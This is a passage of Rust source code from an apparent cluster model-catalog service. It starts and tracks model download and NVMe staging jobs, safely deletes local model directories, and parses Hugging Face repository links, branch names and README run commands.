            repository: req.repository,
            revision: req.revision,
            dir_name,
            target_dir,
            target_nodes: Vec::new(),
            roce_flag: None,
            roce_proxy: false,
            transfer_streams: None,
            source: req.source,
            warnings: Vec::new(),
            requested_by: key.to_owned(),
            started_at: now_millis(),
            finished_at: None,
            error: None,
            log: Vec::new(),
        };
        inner.current = Some(job.clone());
        inner.cancel_tx = Some(cancel_tx);
        inner.lease = Some(lease);
        job
    };
    app.catalog.persist_latest();
    let _ = app
        .catalog
        .events
        .send(DownloadEvent::State(Box::new(job.clone())));
    audit_catalog(
        app,
        "download_requested",
        json!({
            "job": job.id,
            "mode": job.mode,
            "target": job.target,
            "repository": job.repository,
            "revision": job.revision,
            "target_dir": job.target_dir,
            "key": key,
        }),
    )
    .await;

    let app_bg = app.clone();
    let job_bg = job.clone();
    tokio::spawn(run_download_job(app_bg, job_bg, cancel_rx));
    Ok(job)
}

/// Stage a prepared FLARE core (from Hugging Face `ORG/REPO` or from cold storage `/mnt/models/...`)
/// directly into target Sparks' local NVMe Orbit caches via `flare orbit push --to NODE,...`.
pub async fn start_core_push(
    app: &Arc<App>,
    key: &str,
    req: CorePushRequest,
) -> Result<DownloadJob, CatalogError> {
    let raw_core = req.core.trim();
    if raw_core.is_empty() || !crate::control::is_safe_token(raw_core, true) {
        return Err(CatalogError::BadRequest(format!(
            "invalid core reference '{raw_core}'"
        )));
    }
    if req.nodes.is_empty() {
        return Err(CatalogError::BadRequest(
            "nodes must name at least one target Spark node".into(),
        ));
    }
    let mut clean_nodes = Vec::with_capacity(req.nodes.len());
    for n in &req.nodes {
        let t = n.trim();
        if t.is_empty() || !crate::control::is_safe_token(t, false) {
            return Err(CatalogError::BadRequest(format!(
                "invalid target node name '{t}'"
            )));
        }
        if !clean_nodes.iter().any(|x: &String| x == t) {
            clean_nodes.push(t.to_owned());
        }
    }
    let revision = match req
        .revision
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        Some(rev) => {
            if !is_valid_revision(rev) {
                return Err(CatalogError::BadRequest(format!(
                    "invalid revision '{rev}'"
                )));
            }
            rev.to_owned()
        }
        None => String::new(),
    };
    if let Some(streams) = req.transfer_streams
        && !(1..=64).contains(&streams)
    {
        return Err(CatalogError::BadRequest(
            "transfer_streams must be in 1..=64".into(),
        ));
    }

    let (roce_flag, _transport, mut push_warnings) = crate::control::resolve_roce_transport(
        &app.config.topology,
        &clean_nodes,
        req.roce_topology.as_deref(),
    )
    .map_err(CatalogError::BadRequest)?;
    push_warnings.extend(crate::control::check_rdma_links_for_nodes(
        &app.store.live(),
        &clean_nodes,
    ));

    let dir_name = if revision.is_empty() {
        default_dir_name(raw_core)
    } else {
        core_dir_name(raw_core, &revision)
    };
    let (cancel_tx, cancel_rx) = watch::channel(None);
    let initial_log: Vec<String> = push_warnings
        .iter()
        .map(|w| format!("[chaldea warning] {w}"))
        .collect();
    let job = {
        let mut inner = app
            .catalog
            .downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if let Some(cur) = inner
            .current
            .as_ref()
            .filter(|j| j.state == DownloadState::Running)
        {
            return Err(CatalogError::Conflict(format!(
                "download/stage job {} ({}) is already running",
                cur.id, cur.repository
            )));
        }
        let lease = app
            .fleet_lease
            .try_acquire("download", format!("orbit push {raw_core}"))
            .map_err(|h| {
                CatalogError::Conflict(format!("fleet is busy: {} ({})", h.owner, h.reason))
            })?;
        inner.next_id += 1;
        let id = inner.next_id;
        let job = DownloadJob {
            id,
            state: DownloadState::Running,
            mode: DownloadMode::OrbitPush,
            target: DownloadTarget::OrbitNodes,
            repository: raw_core.to_owned(),
            revision,
            dir_name,
            target_dir: PathBuf::from(format!("orbit:{}", clean_nodes.join(","))),
            target_nodes: clean_nodes.clone(),
            roce_flag: roce_flag.map(str::to_owned),
            roce_proxy: req.roce_proxy.unwrap_or(false),
            transfer_streams: req.transfer_streams,
            source: Some("orbit_push".into()),
            warnings: push_warnings,
            requested_by: key.to_owned(),
            started_at: now_millis(),
            finished_at: None,
            error: None,
            log: initial_log,
        };
        inner.current = Some(job.clone());
        inner.cancel_tx = Some(cancel_tx);
        inner.lease = Some(lease);
        job
    };
    app.catalog.persist_latest();
    let _ = app
        .catalog
        .events
        .send(DownloadEvent::State(Box::new(job.clone())));
    audit_catalog(
        app,
        "core_push_requested",
        json!({
            "job": job.id,
            "core": job.repository,
            "revision": job.revision,
            "nodes": job.target_nodes,
            "roce_flag": job.roce_flag,
            "transfer_streams": job.transfer_streams,
            "key": key,
        }),
    )
    .await;

    let app_bg = app.clone();
    let job_bg = job.clone();
    tokio::spawn(run_download_job(app_bg, job_bg, cancel_rx));
    Ok(job)
}

async fn run_download_job(
    app: Arc<App>,
    job: DownloadJob,
    mut cancel_rx: watch::Receiver<Option<String>>,
) {
    let (program_display, cmd) = match job.mode {
        DownloadMode::OrbitPush => {
            let mut c = Command::new(&app.flare.program);
            c.args([
                "orbit",
                "push",
                &job.repository,
                "--to",
                &job.target_nodes.join(","),
            ]);
            if let Some(flag) = &job.roce_flag {
                c.arg(flag);
            }
            if job.roce_proxy {
                c.arg("--roce-proxy");
            }
            if let Some(streams) = job.transfer_streams {
                c.args(["--transfer-streams", &streams.to_string()]);
            }
            if !job.revision.is_empty() {
                c.args(["--revision", &job.revision]);
            }
            c.envs(app.flare.environment.iter().cloned());
            (app.flare.program.display().to_string(), c)
        }
        DownloadMode::Flare => {
            let mut c = Command::new(&app.flare.program);
            c.args(["download", &job.repository, "--revision", &job.revision]);
            c.envs(app.flare.environment.iter().cloned());
            (app.flare.program.display().to_string(), c)
        }
        DownloadMode::Relocate => {
            unreachable!("relocate jobs execute through run_relocate_job")
        }
        DownloadMode::Hf => {
            if let Err(e) = tokio::fs::create_dir_all(&job.target_dir).await {
                let err = format!("cannot create {}: {e}", job.target_dir.display());
                if let Some(done) =
                    app.catalog
                        .finish_download(job.id, DownloadState::Failed, Some(err))
                {
                    audit_catalog(&app, "download_finished", json!(done)).await;
                }
                return;
            }
            let mut c = Command::new(&app.config.catalog.hf_program);
            c.args([
                "download",
                &job.repository,
                "--revision",
                &job.revision,
                "--local-dir",
            ])
            .arg(&job.target_dir);
            (app.config.catalog.hf_program.display().to_string(), c)
        }
    };

    let timeout = Duration::from_secs(app.config.catalog.timeout_seconds.max(60));
    let app_log = app.clone();
    let job_id = job.id;
    let (state, error) =
        match crate::proc_runner::run_streaming(cmd, timeout, Some(&mut cancel_rx), move |line| {
            app_log.catalog.push_download_line(job_id, line)
        })
        .await
        {
            Ok(crate::proc_runner::RunOutcome::Exited(st)) if st.success() => {
                (DownloadState::Succeeded, None)
            }
            Ok(crate::proc_runner::RunOutcome::Exited(st)) => (
                DownloadState::Failed,
                Some(format!("{} download exited with {st}", job.mode)),
            ),
            Ok(crate::proc_runner::RunOutcome::TimedOut) => (
                DownloadState::Failed,
                Some(format!("download timed out after {} s", timeout.as_secs())),
            ),
            Ok(crate::proc_runner::RunOutcome::Cancelled(by)) => {
                (DownloadState::Cancelled, Some(format!("cancelled by {by}")))
            }
            Err(e) => (
                DownloadState::Failed,
                Some(format!("cannot run {program_display}: {e}")),
            ),
        };

    if state == DownloadState::Succeeded
        && matches!(job.mode, DownloadMode::Flare | DownloadMode::OrbitPush)
    {
        app.invalidate_cores().await;
    }

    if state == DownloadState::Succeeded && job.mode == DownloadMode::Hf {
        let sidecar = DownloadSidecar {
            repository: job.repository.clone(),
            revision: job.revision.clone(),
            source: job.source.clone(),
            downloaded_at: now_millis(),
        };
        if let Ok(text) = serde_json::to_string_pretty(&sidecar) {
            let _ = tokio::fs::write(job.target_dir.join(SIDECAR_FILE), text).await;
        }
        // If a platform branch (e.g. `gb10`) omitted `publisher.json`, try fetching it from `main`
        // so `--publisher-keys <dir>/publisher.json` works offline out-of-the-box.
        let pub_path = job.target_dir.join("publisher.json");
        if job.target == DownloadTarget::Cores
            && job.revision != "main"
            && tokio::fs::metadata(&pub_path).await.is_err()
        {
            let url = format!(
                "https://huggingface.co/{}/raw/main/publisher.json",
                job.repository
            );
            if let Ok(raw) = fetch_text(&url).await
                && serde_json::from_str::<Value>(&raw)
                    .ok()
                    .is_some_and(|v| v.is_object())
                && tokio::fs::write(&pub_path, raw).await.is_ok()
            {
                app.catalog.push_download_line(
                    job.id,
                    "[chaldea] fetched publisher.json from main branch for offline trust verification".into(),
                );
            }
        }
    }

    if let Some(done) = app.catalog.finish_download(job.id, state, error) {
        audit_catalog(&app, "download_finished", json!(done)).await;
        if app.config.notify.on_download_complete && done.state != DownloadState::Cancelled {
            let (title, priority, tags, body) = if done.state == DownloadState::Succeeded {
                (
                    format!("Chaldea: downloaded {}", done.repository),
                    "default",
                    "white_check_mark",
                    format!(
                        "{} download of {} @ {} completed.",
                        done.mode, done.repository, done.revision
                    ),
                )
            } else {
                (
                    format!("Chaldea: download failed ({})", done.repository),
                    "high",
                    "warning",
                    format!(
                        "{} download of {} @ {} failed: {}",
                        done.mode,
                        done.repository,
                        done.revision,
                        done.error.as_deref().unwrap_or("unknown error")
                    ),
                )
            };
            let _ = crate::notify::send(&app.config.notify, &title, priority, tags, &body).await;
        }
    }
}

/// Safely delete a direct model subdirectory inside `catalog.models_dir` (default) or
/// `catalog.cores_dir` (`target = "cores"`).
pub async fn delete_local_model(
    app: &Arc<App>,
    key: &str,
    req: DeleteModelRequest,
) -> Result<Value, CatalogError> {
    if !is_valid_dir_name(&req.dir_name) {
        return Err(CatalogError::BadRequest(format!(
            "invalid model directory name '{}'",
            req.dir_name
        )));
    }
    let (target_kind, root_dir): (DownloadTarget, PathBuf) =
        match req.target.as_deref().unwrap_or("models") {
            "models" => (
                DownloadTarget::Models,
                app.config.catalog.models_dir.clone(),
            ),
            "cores" => (
                DownloadTarget::Cores,
                app.config.catalog.effective_cores_dir(),
            ),
            other => {
                return Err(CatalogError::BadRequest(format!(
                    "invalid delete target '{other}' (expected 'models' or 'cores')"
                )));
            }
        };
    let candidate = root_dir.join(&req.dir_name);
    let meta = tokio::fs::symlink_metadata(&candidate).await.map_err(|e| {
        if e.kind() == std::io::ErrorKind::NotFound {
            CatalogError::NotFound(format!(
                "{target_kind} directory '{}' not found in {}",
                req.dir_name,
                root_dir.display()
            ))
        } else {
            CatalogError::Internal(format!("cannot inspect {}: {e}", candidate.display()))
        }
    })?;
    if meta.file_type().is_symlink() || !meta.is_dir() {
        return Err(CatalogError::BadRequest(format!(
            "target must be a real directory inside {}",
            root_dir.display()
        )));
    }

    let canon_root = tokio::fs::canonicalize(&root_dir).await.map_err(|e| {
        CatalogError::Internal(format!("cannot resolve {}: {e}", root_dir.display()))
    })?;
    let canon_target = tokio::fs::canonicalize(&candidate)
        .await
        .map_err(|e| CatalogError::Internal(format!("cannot resolve target: {e}")))?;
    if canon_target.parent() != Some(canon_root.as_path()) {
        return Err(CatalogError::BadRequest(format!(
            "refusing to delete path outside {}",
            root_dir.display()
        )));
    }

    // Refuse if an active download is writing to this directory.
    if let (Some(cur), _) = app.catalog.download_snapshot()
        && cur.state == DownloadState::Running
    {
        let same_slot = cur.target == target_kind && cur.dir_name == req.dir_name;
        let same_canon = tokio::fs::canonicalize(&cur.target_dir)
            .await
            .ok()
            .is_some_and(|p| p == canon_target);
        if same_slot || same_canon {
            return Err(CatalogError::Conflict(format!(
                "cannot delete '{}': download job {} is currently writing to it",
                req.dir_name, cur.id
            )));
        }
    }

    // Refuse if a currently running Flare group (saved OR unsaved/ephemeral) uses this directory.
    // Fail closed if Orbit cannot be queried so we never delete an active model blind.
    // On `dry_run: true`, run every safety check without acquiring the mutating fleet lease.
    let _lease = if req.dry_run {
        None
    } else {
        Some(
            app.fleet_lease
                .try_acquire("delete", format!("delete {}", req.dir_name))
                .map_err(|h| {
                    CatalogError::Conflict(format!("fleet is busy: {} ({})", h.owner, h.reason))
                })?,
        )
    };
    let ls = app.ls().await.map_err(|e| {
        CatalogError::Conflict(format!(
            "cannot verify running groups before deleting '{}': {}",
            req.dir_name, e.0
        ))
    })?;
    check_dir_unused_by_running_groups(
        app,
        &ls,
        &req.dir_name,
        &candidate,
        &canon_target,
        "delete",
    )
    .await?;

    if req.dry_run {
        let path_for_scan = canon_target.clone();
        let (preview, fp) = tokio::task::spawn_blocking(move || {
            let preview = scan_dir_stats(&path_for_scan, DirWalkCap::Preview);
            let fp = compute_dir_fingerprint(&path_for_scan);
            (preview, fp)
        })
        .await
        .unwrap_or_default();
        let mut warnings = Vec::new();
        if let Some(holder) = app.fleet_lease.current() {
            warnings.push(format!(
                "fleet is currently busy: {} ({}); confirm will be blocked until it finishes",
                holder.owner, holder.reason
            ));
        }
        if preview.truncated {
            warnings.push(
                "directory walk hit preview entry/depth cap; byte total is a lower bound"
                    .to_owned(),
            );
        }
        if fp.incomplete {
            warnings.push(format!(
                "directory appears incomplete: {}",
                fp.incomplete_reasons.join("; ")
            ));
        }
        return Ok(json!({
            "dry_run": true,
            "action": "models_delete",
            "dir_name": req.dir_name,
            "target": target_kind,
            "path": canon_target,
            "would_free_bytes": preview.bytes,
            "file_count": preview.file_count,
            "weight_files": fp.weight_files,
            "sample_files": preview.sample_files,
            "fingerprint": fp.fingerprint,
            "truncated": preview.truncated,
            "warnings": warnings,
        }));
    }

    let path_for_size = canon_target.clone();
    let stats =
        tokio::task::spawn_blocking(move || scan_dir_stats(&path_for_size, DirWalkCap::Exact))
            .await
            .map_err(|e| CatalogError::Internal(format!("directory size scan failed: {e}")))?;
    let bytes = stats.bytes;

    if !req.confirm {
        return Err(CatalogError::BadRequest(format!(
            "pass confirm=true to delete '{}' ({:.2} GiB)",
            req.dir_name,
            bytes as f64 / (1024.0 * 1024.0 * 1024.0)
        )));
    }

    tokio::fs::remove_dir_all(&canon_target)
        .await
        .map_err(|e| {
            CatalogError::Internal(format!("cannot remove {}: {e}", canon_target.display()))
        })?;

    audit_catalog(
        app,
        "model_deleted",
        json!({
            "target": target_kind,
            "dir_name": req.dir_name,
            "path": canon_target,
            "freed_bytes": bytes,
            "truncated": stats.truncated,
            "key": key,
        }),
    )
    .await;

    Ok(json!({
        "deleted": req.dir_name,
        "target": target_kind,
        "path": canon_target,
        "freed_bytes": bytes,
        "truncated": stats.truncated,
    }))
}

pub fn download_event_to_json(ev: &DownloadEvent) -> (&'static str, Value) {
    match ev {
        DownloadEvent::Line { job, line } => ("line", json!({ "job": job, "line": line })),
        DownloadEvent::State(job) => ("state", json!(job)),
    }
}

// ---- Phase 2: Published FLARE Core Inspector & Catalog -----------------------------------------

/// Known NVIDIA Flare GPU platform identifiers (Ampere `ga*` & Blackwell `gb*`).
const FLARE_PLATFORMS: &[&str] = &[
    "gb300", "gb207", "gb206", "gb205", "gb203", "gb202", "gb120", "gb112", "gb102", "gb100",
    "gb10b", "gb10", "ga10b", "ga107", "ga106", "ga104", "ga103", "ga102", "ga100",
];

/// Parse a Hugging Face link or shorthand into `(owner/repo, optional_revision)`.
///
/// Accepts:
/// - `https://huggingface.co/JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE`
/// - `https://huggingface.co/local-inference-lab/DeepSeek-V4.1-Flash-1017-FLARE/tree/gb10`
/// - `https://huggingface.co/org/repo/blob/gb202/README.md`
/// - `hf.co/org/repo`
/// - `org/repo@gb10-tp2`
/// - `org/repo`
pub fn parse_hf_link(raw: &str) -> Option<(String, Option<String>)> {
    let trimmed = raw.trim().trim_end_matches('/');
    if trimmed.is_empty() {
        return None;
    }
    let stripped = trimmed
        .strip_prefix("https://huggingface.co/")
        .or_else(|| trimmed.strip_prefix("http://huggingface.co/"))
        .or_else(|| trimmed.strip_prefix("https://hf.co/"))
        .or_else(|| trimmed.strip_prefix("http://hf.co/"))
        .or_else(|| trimmed.strip_prefix("huggingface.co/"))
        .or_else(|| trimmed.strip_prefix("hf.co/"))
        .unwrap_or(trimmed);
    let no_query = stripped.split(['?', '#']).next().unwrap_or(stripped);
    let parts: Vec<&str> = no_query.split('/').filter(|p| !p.is_empty()).collect();
    if parts.len() < 2 {
        return None;
    }
    let owner = parts[0];
    let (repo_name, at_rev) = match parts[1].split_once('@') {
        Some((r, rev)) if !rev.is_empty() => (r, Some(rev.to_owned())),
        _ => (parts[1], None),
    };
    let repo = format!("{owner}/{repo_name}");
    if !is_valid_hf_repo(&repo) {
        return None;
    }
    let url_rev = if parts.len() >= 4 && matches!(parts[2], "tree" | "blob" | "resolve") {
        Some(parts[3].to_owned())
    } else {
        None
    };
    let rev = at_rev.or(url_rev).filter(|r| is_valid_revision(r));
    Some((repo, rev))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct CoreBranchClass {
    pub platform: String,
    pub tp_size: Option<u32>,
    pub archive: bool,
}

/// Classify a Hugging Face branch name (e.g. `gb10`, `gb10-tp2`, `gb202-preview`, `gb10-tp2-mtp-20261102`)
/// into its NVIDIA Flare platform, optional TP rank count, and whether it looks like an archive/preview.
pub fn classify_core_branch(branch: &str) -> Option<CoreBranchClass> {
    let lower = branch.trim().to_ascii_lowercase();
    let platform = FLARE_PLATFORMS.iter().copied().find(|&p| {
        lower == p || lower.starts_with(&format!("{p}-")) || lower.starts_with(&format!("{p}_"))
    })?;
    let suffix = lower.strip_prefix(platform).unwrap_or("");
    let tokens: Vec<&str> = suffix.split(['-', '_']).filter(|t| !t.is_empty()).collect();
    let mut tp_size = None;
    let mut archive = false;
    for tok in &tokens {
        if let Some(rest) = tok.strip_prefix("tp")
            && let Ok(n) = rest.parse::<u32>()
            && n > 0
            && n <= 64
        {
            tp_size = Some(n);
            continue;
        }
        if tok.len() >= 8 && tok.bytes().all(|b| b.is_ascii_digit()) {
            archive = true;
        }
        if matches!(*tok, "preview" | "legacy" | "archive" | "old") {
            archive = true;
        }
    }
    Some(CoreBranchClass {
        platform: platform.to_owned(),
        tp_size,
        archive,
    })
}

/// Read the cluster's GPU hardware revision (e.g. `"gb10"`) and total GPU count from live metrics.
pub fn detect_cluster_hardware(store: &Store) -> (Option<String>, usize) {
    let live = store.live();
    let Some(nodes) = live["nodes"].as_object() else {
        return (None, 0);
    };
    let mut platform: Option<String> = None;
    let mut gpus = 0usize;
    for node in nodes.values() {
        if let Some(arr) = node["gpus"].as_array() {
            gpus += arr.len();
            if platform.is_none() {
                for g in arr {
                    if let Some(rev) = g["revision"].as_str().filter(|s| !s.is_empty()) {
                        platform = Some(rev.to_ascii_lowercase());
                        break;
                    }
                }
            }
        }
    }
    (platform, gpus)
}

fn evaluate_branch_compat(
    class: &CoreBranchClass,
    cluster_platform: Option<&str>,
    cluster_gpus: usize,
) -> (bool, Option<String>) {
    if let Some(cp) = cluster_platform {
        let same_plat = cp == class.platform
            || (cp == "gb10" && class.platform == "gb10b")
            || (cp == "gb10b" && class.platform == "gb10");
        if !same_plat {
            return (
                false,
                Some(format!("built for {} (cluster is {cp})", class.platform)),
            );
        }
    }
    if let Some(tp) = class.tp_size
        && cluster_gpus > 0
        && (tp as usize) > cluster_gpus
    {
        return (
            false,
            Some(format!(
                "requires TP{tp} ({tp} GPUs), cluster currently has {cluster_gpus}"
            )),
        );
    }
    (true, None)
}

fn core_dir_name(repo: &str, revision: &str) -> String {
    let base = default_dir_name(repo);
    let rev_safe: String = revision
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.' {
                c
            } else {
                '-'
            }
        })
        .collect();
    format!("{base}-{rev_safe}")
}

fn format_flare_download_cmd(repo: &str, revision: &str) -> String {
    format!("flare download {repo} --revision {revision}")
}

fn encode_hf_revision(rev: &str) -> String {
    rev.replace('%', "%25").replace('/', "%2F")
}

async fn fetch_hf_branch_tree(repo: &str, branch: &str) -> Option<(u64, usize, bool, bool)> {
    let enc_branch = encode_hf_revision(branch);
    let url = format!("https://huggingface.co/api/models/{repo}/tree/{enc_branch}?recursive=true");
    let text = fetch_text(&url).await.ok()?;
    let val: Value = serde_json::from_str(&text).ok()?;
    let items = val.as_array()?;
    let mut total_bytes = 0u64;
    let mut file_count = 0usize;
    let mut has_engram = false;
    let mut has_publisher_json = false;
    for item in items {
        if item["type"].as_str() != Some("file") {
            continue;
        }
        file_count += 1;
        let size = item["lfs"]["size"]
            .as_u64()
            .or_else(|| item["size"].as_u64())
            .unwrap_or(0);
        total_bytes = total_bytes.saturating_add(size);
        if let Some(path) = item["path"].as_str() {
            let lower = path.to_ascii_lowercase();
            if lower.contains("engram") {
                has_engram = true;
            }
            if lower == "publisher.json" || lower.ends_with("/publisher.json") {
                has_publisher_json = true;
            }
        }
    }
    Some((total_bytes, file_count, has_engram, has_publisher_json))
}

async fn fetch_core_repo_entry(
    repo: &str,
    source_name: &str,
    requested_revision: Option<String>,
    cluster_platform: Option<&str>,
    cluster_gpus: usize,
    cores_dir: &Path,
    include_trees: bool,
) -> Result<CoreRepoEntry, String> {
    let meta_url = format!("https://huggingface.co/api/models/{repo}");
    let refs_url = format!("https://huggingface.co/api/models/{repo}/refs");
    let (meta_res, refs_res) = tokio::join!(fetch_text(&meta_url), fetch_text(&refs_url));
    let meta: Value = serde_json::from_str(&meta_res?)
        .map_err(|e| format!("invalid HF model metadata for {repo}: {e}"))?;
    let refs: Value =
        serde_json::from_str(&refs_res?).map_err(|e| format!("invalid HF refs for {repo}: {e}"))?;

    let tags: Vec<String> = meta["tags"]
        .as_array()
        .map(|a| {
            a.iter()
                .filter_map(Value::as_str)
                .map(str::to_owned)
                .collect()
        })
        .unwrap_or_default();
    let base_model = meta["cardData"]["base_model"]
        .as_str()
        .map(str::to_owned)
        .or_else(|| {
            tags.iter()
                .find_map(|t| t.strip_prefix("base_model:").map(str::to_owned))
        });
    let license = meta["cardData"]["license"]
        .as_str()
        .map(str::to_owned)
        .or_else(|| {
            tags.iter()
                .find_map(|t| t.strip_prefix("license:").map(str::to_owned))
        });
    let last_modified = meta["lastModified"].as_str().map(str::to_owned);
    let likes = meta["likes"].as_u64().unwrap_or(0);
    let gated = meta["gated"].as_bool().unwrap_or(false)
        || meta["gated"].as_str().is_some_and(|s| s != "false");

    let branches = refs["branches"].as_array().cloned().unwrap_or_default();
    let mut raw_variants = Vec::new();
    let mut platform_set = BTreeSet::new();
    for b in branches {
        let Some(name) = b["name"].as_str() else {
            continue;
        };
        let commit = b["targetCommit"].as_str().unwrap_or("").to_owned();
        let Some(class) = classify_core_branch(name) else {
            continue;
        };
        platform_set.insert(class.platform.clone());
        raw_variants.push((name.to_owned(), commit, class));
    }

    // Optionally fetch per-branch file trees (sizes, Engram presence, publisher.json) in parallel.
    let mut tree_map: HashMap<String, (u64, usize, bool, bool)> = HashMap::new();
    if include_trees && !raw_variants.is_empty() {
        let sem = Arc::new(Semaphore::new(6));
        let mut handles = Vec::new();
        for (name, _, _) in &raw_variants {
            let sem = sem.clone();
            let r = repo.to_owned();
            let b = name.clone();
            handles.push(tokio::spawn(async move {
                let _p = sem.acquire_owned().await.ok();
                let res = fetch_hf_branch_tree(&r, &b).await;
                (b, res)
            }));
        }
        for h in handles {
            if let Ok((b, Some(info))) = h.await {
                tree_map.insert(b, info);
            }
        }
    }

    let mut variants = Vec::with_capacity(raw_variants.len());
    for (rev, commit, class) in raw_variants {
        let (matches_cluster, compat_note) =
            evaluate_branch_compat(&class, cluster_platform, cluster_gpus);
        let dir_name = core_dir_name(repo, &rev);
        let target_dir = cores_dir.join(&dir_name);
        let local_status = if target_dir.is_dir() {
            match read_sidecar(&target_dir) {
                Some(sc) if sc.revision == rev || sc.revision == commit => "up_to_date",
                Some(_) => "update_available",
                None => "present_unverified",
            }
        } else {
            "not_downloaded"
        };
        let tree = tree_map.get(&rev).copied();
        variants.push(CoreBranchVariant {
            flare_command: format_flare_download_cmd(repo, &rev),
            hf_command: format_hf_command(repo, &rev, &target_dir),
            revision: rev,
            platform: class.platform,
            tp_size: class.tp_size,
            archive: class.archive,
            target_commit: commit,
            matches_cluster,
            compat_note,
            total_bytes: tree.map(|t| t.0),
            file_count: tree.map(|t| t.1),
            has_engram: tree.map(|t| t.2),
            has_publisher_json: tree.map(|t| t.3),
            dir_name,
            local_status,
            cached_on_nodes: Vec::new(),
        });
    }
    // Sort: cluster-compatible & non-archive first, then by revision name.
    variants.sort_by(|a, b| {
        b.matches_cluster
            .cmp(&a.matches_cluster)
            .then(a.archive.cmp(&b.archive))
            .then(a.revision.cmp(&b.revision))
    });

    let modality = infer_core_repo_modality(repo, base_model.as_deref(), &tags);

    Ok(CoreRepoEntry {
        repository: repo.to_owned(),
        source_name: source_name.to_owned(),
        requested_revision,
        base_model,
        license,
        last_modified,
        likes,
        gated,
        tags,
        modality,
        platforms: platform_set.into_iter().collect(),
        variants,
    })
}

fn infer_core_repo_modality(
    repo: &str,
    base_model: Option<&str>,
    tags: &[String],
) -> Option<String> {
    let tag_lc: Vec<String> = tags.iter().map(|t| t.to_ascii_lowercase()).collect();
    if tag_lc.iter().any(|t| {
        matches!(
            t.as_str(),
            "omni" | "any-to-any" | "multimodal-omni" | "cosmos3_omni"
        )
    }) {
        return Some("omni".to_owned());
    }
    let combined = format!("{} {}", repo, base_model.unwrap_or_default()).to_ascii_lowercase();
    if combined.contains("cosmos3-super") || combined.contains("-omni") {
        return Some("omni".to_owned());
    }
    if tag_lc.iter().any(|t| {
        matches!(
            t.as_str(),
            "text-to-image" | "image-to-image" | "text-to-video" | "diffusion"
        )
    }) {
        return Some("diffusion".to_owned());
    }
    if [
        "z-image",
        "qwen-image",
        "flux.",
        "flux-",
        "minimax-h3-image",
    ]
    .iter()
    .any(|kw| combined.contains(kw))
    {
        return Some("diffusion".to_owned());
    }
    None
}

fn format_diffusion_export_command(e: &RawRecipeEntry) -> Option<String> {
    let modality = e.modality.as_deref()?;
    if !matches!(modality, "diffusion" | "omni") {
        return None;
    }
    let alias = e.alias.trim();
    if alias.is_empty() || alias.bytes().any(|b| b < 0x20 || b == 0x7f) {
        return None;
    }
    // `ignition-diffusion export --gpus` targets local GPUs on a single host; only synthesize a
    // ready-to-run single-GPU command when the recipe supports TP1 (multi-rank recipes such as
    // `minimax-h3-image` declare `ranks={2,4,8}` even when multi-rank capture is unsupported).
    if !e.tp_sizes.contains(&1) {
        return None;
    }
    Some(crate::maint::shell_join(&[
        "ignition-diffusion".to_owned(),
        "export".to_owned(),
        alias.to_owned(),
        "--gpus".to_owned(),
        "0".to_owned(),
    ]))
}

/// Prefer the recipe catalog's modality when a FLARE core repo (or its `base_model`) matches a
/// known recipe's source `repository` (case-insensitive), keeping Recipes and Cores consistent.
fn apply_recipe_modality(entry: &mut CoreRepoEntry, index: &HashMap<String, String>) {
    if index.is_empty() {
        return;
    }
    if let Some(m) = index.get(&entry.repository.to_ascii_lowercase()) {
        entry.modality = Some(m.clone());
        return;
    }
    if let Some(bm) = &entry.base_model
        && let Some(m) = index.get(&bm.to_ascii_lowercase())
    {
        entry.modality = Some(m.clone());
    }
}

#[derive(Clone, Debug, Default, Serialize, Deserialize, PartialEq)]
pub struct RecommendedRunFlags {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub embedding_table_storage: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub embedding_table_cache_size: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub embedding_table_workers: Option<u32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub embedding_table_resident_scales: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub mtp_draft_tokens: Option<u32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub mtp_adaptive_verification: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub mtp_adaptive_verification_alpha: Option<f64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub lossless_kv_compression: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub memory_limit: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
}

/// Extract `flare run` / `flare orbit run` commands and structured serving flags from a model card README.
pub fn extract_readme_run_recommendations(readme: &str) -> (Vec<String>, RecommendedRunFlags) {
    let mut commands = Vec::new();
    let mut in_fence = false;
    let mut acc = String::new();
    let flush = |acc: &mut String, commands: &mut Vec<String>| {
        let joined = acc.split_whitespace().collect::<Vec<_>>().join(" ");
        acc.clear();
        if joined.starts_with("flare run ") || joined.starts_with("flare orbit run ") {
            commands.push(joined);
        }
    };

    for raw_line in readme.lines() {
        let line = raw_line.trim();
        if line.starts_with("```") {
            if in_fence {
                flush(&mut acc, &mut commands);
            }
            in_fence = !in_fence;
            continue;
        }
        if !in_fence {
            continue;
        }
        if line.is_empty() || line.starts_with('#') {
            flush(&mut acc, &mut commands);
            continue;
        }
        let continued = line.ends_with('\\');
        let piece = line.trim_end_matches('\\').trim();
        if !acc.is_empty() {
            acc.push(' ');
        }
        acc.push_str(piece);
        if !continued {
            flush(&mut acc, &mut commands);
        }
    }
    flush(&mut acc, &mut commands);

    // Prefer a command mentioning `--rank 0`, `orbit run`, or `gb10`; fallback to first found.
    let best = commands
        .iter()
        .find(|c| c.contains("orbit run"))
        .or_else(|| commands.iter().find(|c| c.contains("--rank 0")))
        .or_else(|| commands.iter().find(|c| c.contains("gb10")))
        .or_else(|| commands.first());

    let mut flags = RecommendedRunFlags::default();
    if let Some(cmd) = best {
        parse_flags_from_command(cmd, &mut flags);
    } else {
        // Fallback: also scan prose lines mentioning inline `--embedding-table-*` / `--mtp-*` flags.
        parse_flags_from_command(readme, &mut flags);
    }
    (commands, flags)
}

fn parse_flags_from_command(text: &str, flags: &mut RecommendedRunFlags) {
    let tokens: Vec<&str> = text
        .split_whitespace()
        .map(|t| t.trim_matches(|c: char| matches!(c, '`' | ',' | ')' | '(' | ';')))
        .collect();
    let mut i = 0;
    while i < tokens.len() {
        let tok = tokens[i];
